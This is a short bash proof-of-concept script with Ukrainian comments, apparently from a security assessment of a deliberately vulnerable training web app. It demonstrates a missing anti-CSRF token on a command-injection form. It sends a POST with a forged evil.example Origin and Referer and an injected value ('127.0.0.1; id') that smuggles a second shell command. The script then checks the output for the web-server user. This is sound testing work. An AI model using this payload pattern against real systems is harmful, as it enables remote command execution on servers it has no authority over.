#!/usr/bin/env bash
# V-06 CWE-352: відсутність анти-CSRF у формі Command Injection (exec, low).
# Демонструємо, що запит проходить БЕЗ user_token і без перевірки Referer/Origin —
# тобто сторонній сайт може змусити браузер жертви виконати ін'єкцію команд.
set -euo pipefail; cd "$(dirname "$0")"; source ./_lib.sh
JAR=$(mktemp); trap 'rm -f "$JAR"' EXIT
login "$JAR"; set_level "$JAR" low
echo "[V-06] POST exec БЕЗ user_token, з підробленим Origin стороннього сайта"
RESP=$(curl -s -b "$JAR" -H "Origin: http://evil.example" -H "Referer: http://evil.example/csrf.html" \
  --data-urlencode "ip=127.0.0.1; id" --data-urlencode "Submit=Submit" "$BASE/vulnerabilities/exec/")
echo "$RESP" | sed -n '/<pre>/,/<\/pre>/p' | sed 's/<[^>]*>//g'
if echo "$RESP" | grep -q 'uid=33(www-data)'; then echo "[V-06] ПІДТВЕРДЖЕНО: форма exec не захищена анти-CSRF токеном → CSRF+CMDi"; else echo "[V-06] не відтворено (ймовірно, виправлено)"; exit 1; fi
echo "[V-06] Демо-сторінка атакувальника: evidence/V-06/attacker.html"
